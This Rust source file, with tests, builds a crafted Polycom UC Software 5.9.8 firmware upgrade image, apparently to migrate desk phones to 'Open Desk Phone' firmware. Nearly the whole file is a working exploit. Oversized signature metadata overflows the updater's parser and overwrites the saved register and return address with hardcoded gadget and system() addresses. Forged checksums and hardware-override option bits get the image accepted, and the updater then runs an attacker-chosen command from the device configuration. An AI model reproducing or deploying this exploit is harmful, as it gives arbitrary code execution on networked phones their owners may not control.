//! The software upgrade image that makes UC Software 5.9.8's updater start
//! the migration: a `.sip.ld` in the stock layout whose signatures overflow
//! the updater's signature parser, so that the updater runs the command the
//! installer keeps in the phone's device configuration instead of going on
//! to install the image.  The image holds no command, so one image serves
//! every installation, and the stock application, which reads the image's
//! headers before the phone restarts into the updater, takes it for a
//! software upgrade.

/// Where the updater's copy of the device configuration keeps the command:
/// the CPE Username of the web interface, `devCfg.tr069.cpeUsername`.
pub const COMMAND_AT: u32 = 0x11_a038 + 0x15_f3;

const FILL: u8 = b'A';
/// The saved `r4` and the return address, each from the start of the
/// parser's copy of the signatures.
const SAVED_R4: usize = 0x2934 - 0x875;
const SAVED_LR: usize = 0x2954 - 0x875;
/// In the updater: the code that moves `r4` into `r0` and returns, and
/// `system`.
const MOVE_R4_TO_R0: u32 = 0x0001_3ec4;
const SYSTEM: u32 = 0x0000_fdf0;
/// The signatures the updater checks before the parser runs; the others
/// reach the parser unchecked.
const CHECKED: [usize; 3] = [3, 4, 7];
/// A header's words, before its strings.
const HEADER: usize = 0x24;

const CONTAINER_META: &[u8] = b"AppType=1;Config=11;Cpu=2048;Dsp=2048;Flash=524288;Gpio2=192;\
     Iter=A;Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=1920;Phy=49152;Region=14;SigKey=152;\
     TargetFlash=64;";
const ELEMENT_META: &[u8] = b"Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=2048;\
     Flash=524288;Gpio2=192;Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=1920;Phy=49152;\
     Region=14;TargetFlash=64;";
/// The metadata's `Checksum` placeholder, which [`padded`] fills in.
const NO_CHECKSUM: &[u8] = b"Checksum=0x00000000;";

/// The image that makes the updater run the command at `command_at`.
pub fn build(command_at: u32) -> Vec<u8> {
    let payload = [b"Open Desk Phone".as_slice(), &[0; 1024][..]].concat();
    let metadata = [ELEMENT_META, NO_CHECKSUM, &signatures(&layout(command_at))].concat();
    let element_header = header(
        &payload,
        &padded(&[
            b"Application",
            b"01-Jan-26 00:00",
            b"0.0.0",
            &metadata,
            b"Copyright (c) 2026 Open Desk Phone",
        ]),
        // The stock Application's options, with bits 25 and 26, with which
        // the updater overrides a hardware mismatch.
        0x02 | 0x0600_0000,
    );
    let mut element = element_header.clone();
    element.extend_from_slice(&payload);

    // The stock container around it: an index entry, which carries a copy
    // of the element's header, then the element.
    let body = [
        &(12 + element_header.len() as u32).to_le_bytes()[..],
        &(element_header.len() as u32).to_le_bytes()[..],
        &0u32.to_le_bytes()[..],
        &element_header[..],
        &element[..],
    ]
    .concat();
    let metadata = [CONTAINER_META, NO_CHECKSUM].concat();
    let mut image = header(
        &body,
        &padded(&[
            b"Container",
            b"01-Jan-26 00:00",
            b"BadRevision",
            &metadata,
            b"Copyright (c) 2009 Polycom, Inc.",
        ]),
        0x80,
    );
    image.extend_from_slice(&body);
    image
}

/// The stack from the parser's copy of the signatures on: filler, the
/// command's address where the parser's `r4` is saved, and a return into
/// the code that hands `r4` to `system`.
fn layout(command_at: u32) -> Vec<u8> {
    let mut layout = vec![FILL; SAVED_LR + 12];
    layout[SAVED_R4..SAVED_R4 + 4].copy_from_slice(&command_at.to_le_bytes());
    for (at, word) in [(SAVED_LR, MOVE_R4_TO_R0), (SAVED_LR + 8, SYSTEM)] {
        layout[at..at + 4].copy_from_slice(&word.to_le_bytes());
    }
    debug_assert!(
        layout.ends_with(&[0, 0]),
        "the layout ends in system's NULs"
    );
    layout
}

/// The `Sig_N` strings that leave `layout` on the stack, under the keys
/// the updater does not check.
fn signatures(layout: &[u8]) -> Vec<u8> {
    // The parser copies each value over the last and ends it with a NUL, so
    // each value is the layout up to one of its NULs, with filler where a
    // longer value covers a NUL that a shorter one's terminator puts back.
    // A value can hold neither NUL nor `;`.
    let values: Vec<Vec<u8>> = (1..layout.len())
        .rev()
        .filter(|&end| layout[end] == 0)
        .map(|end| {
            layout[..end]
                .iter()
                .map(|&b| if b == 0 { FILL } else { b })
                .collect()
        })
        .collect();
    let mut signatures = Vec::new();
    let mut last = 0;
    for (n, value) in (0..32).filter(|n| !CHECKED.contains(n)).zip(values.iter()) {
        signatures.extend_from_slice(format!("Sig_{n}=").as_bytes());
        signatures.extend_from_slice(value);
        signatures.push(b';');
        last = n;
    }
    signatures.extend_from_slice(format!("SigMax={last};").as_bytes());
    signatures
}

/// A container or element header for `payload`, with `strings` after it.
fn header(payload: &[u8], strings: &[u8], options: u32) -> Vec<u8> {
    let mut words = [
        u32::MAX,
        payload.len() as u32,
        (HEADER + strings.len()) as u32,
        0,
        0,
        0,
        byte_sum(payload),
        0,
        options,
    ];
    // An Application's options leave the payload's sum out of the checksum.
    let sum = if options & 0xA == 0 { words[6] } else { 0 };
    words[5] = words[1..5].iter().fold(sum, |sum, &w| sum.wrapping_add(w));
    words
        .iter()
        .flat_map(|w| w.to_le_bytes())
        .chain(strings.iter().copied())
        .collect()
}

/// A header's strings: NUL-separated, ending with a NUL, padded to a
/// word, with the metadata's `Checksum` filled in.
fn padded(strings: &[&[u8]]) -> Vec<u8> {
    let mut strings = strings.join(&0);
    strings.push(0);
    let to_word = (4 - strings.len() % 4) % 4;
    strings.resize(strings.len() + to_word, 0);
    // The checksum is the byte sum of the strings, less the digits of the
    // checksum itself, whose length is fixed.
    let total = byte_sum(&strings).wrapping_sub(byte_sum(b"0x00000000"));
    let at = strings
        .windows(NO_CHECKSUM.len())
        .position(|window| window == NO_CHECKSUM)
        .expect("the metadata holds the checksum's placeholder");
    let checksum = format!("Checksum=0x{total:08x};");
    strings[at..at + checksum.len()].copy_from_slice(checksum.as_bytes());
    strings
}

fn byte_sum(bytes: &[u8]) -> u32 {
    bytes.iter().fold(0, |sum, &b| sum.wrapping_add(b as u32))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn word(at: &[u8]) -> u32 {
        u32::from_le_bytes(at[..4].try_into().unwrap())
    }

    /// A header's checksum words hold, and its metadata states its
    /// checksum.
    fn checked(header: &[u8]) {
        let words = header[..HEADER].chunks(4).map(word).collect::<Vec<_>>();
        let payload_sum = if words[8] & 0xA == 0 { words[6] } else { 0 };
        assert_eq!(
            words[5],
            words[1..5]
                .iter()
                .fold(payload_sum, |sum, &w| sum.wrapping_add(w))
        );
        assert_eq!(words[2] as usize, header.len());
        let strings = &header[HEADER..];
        assert!(strings.ends_with(&[0]));
        const KEY: &[u8] = b"Checksum=0x";
        let at = strings
            .windows(KEY.len())
            .position(|window| window == KEY)
            .unwrap();
        let digits = at + KEY.len();
        let stated = u32::from_str_radix(
            std::str::from_utf8(&strings[digits..digits + 8]).unwrap(),
            16,
        )
        .unwrap();
        // The updater sums the strings as if the checksum's digits were
        // zeros, and leaves out the value.
        let zeroed = [&strings[..digits], &[b'0'; 8][..], &strings[digits + 8..]].concat();
        assert_eq!(
            stated,
            byte_sum(&zeroed).wrapping_sub(byte_sum(b"0x00000000"))
        );
    }

    #[test]
    fn the_signatures_leave_the_chain_on_the_stack() {
        let layout = layout(COMMAND_AT);
        let signatures = signatures(&layout);
        // The parser reads the values in the order of their keys, copies
        // each over the last, and ends each with a NUL.
        let mut stack = vec![0xff; layout.len() + 1];
        let mut keys = Vec::new();
        for (n, value) in (0..32).filter_map(|n| {
            let key = format!("Sig_{n}=").into_bytes();
            let at = signatures
                .windows(key.len())
                .position(|window| window == key)?;
            let end = signatures[at + key.len()..]
                .iter()
                .position(|&b| b == b';')?;
            Some((n, signatures[at + key.len()..at + key.len() + end].to_vec()))
        }) {
            assert!(
                !value.contains(&0) && !value.contains(&b';'),
                "Sig_{n} holds a byte the parser stops at"
            );
            stack[..value.len()].copy_from_slice(&value);
            stack[value.len()] = 0;
            keys.push(n);
        }
        assert_eq!(keys, [0, 1, 2, 5]);
        assert!(signatures.ends_with(b"SigMax=5;"));
        assert_eq!(stack[..layout.len()], layout[..]);
        assert!(stack[layout.len()..].iter().all(|&b| b == 0xff));
        assert_eq!(&stack[SAVED_R4..SAVED_R4 + 4], &COMMAND_AT.to_le_bytes());
        assert_eq!(&stack[SAVED_LR..SAVED_LR + 4], &MOVE_R4_TO_R0.to_le_bytes());
        assert_eq!(&stack[SAVED_LR + 8..SAVED_LR + 12], &SYSTEM.to_le_bytes());
    }

    #[test]
    fn the_image_is_a_container_around_the_element() {
        let image = build(COMMAND_AT);
        let (container, body) = image.split_at(word(&image[8..]) as usize);
        checked(container);
        assert_eq!(word(&container[4..]) as usize, body.len());
        assert_eq!(word(&container[24..]), byte_sum(body));

        let element_at = word(body) as usize;
        let hlen = word(&body[4..]) as usize;
        let element = &body[element_at..];
        assert_eq!(element_at, 12 + hlen);
        checked(&element[..hlen]);
        assert_eq!(&body[12..12 + hlen], &element[..hlen]);
        let payload = &element[hlen..];
        assert_eq!(word(&element[4..]) as usize, payload.len());
        assert_eq!(word(&element[24..]), byte_sum(payload));
        assert_eq!(payload.len(), b"Open Desk Phone".len() + 1024);
        assert!(payload.starts_with(b"Open Desk Phone"));
        // An Application that differs from the phone's, which the updater
        // takes for a new one.
        assert!(element[HEADER..].starts_with(b"Application\0"));
    }
}
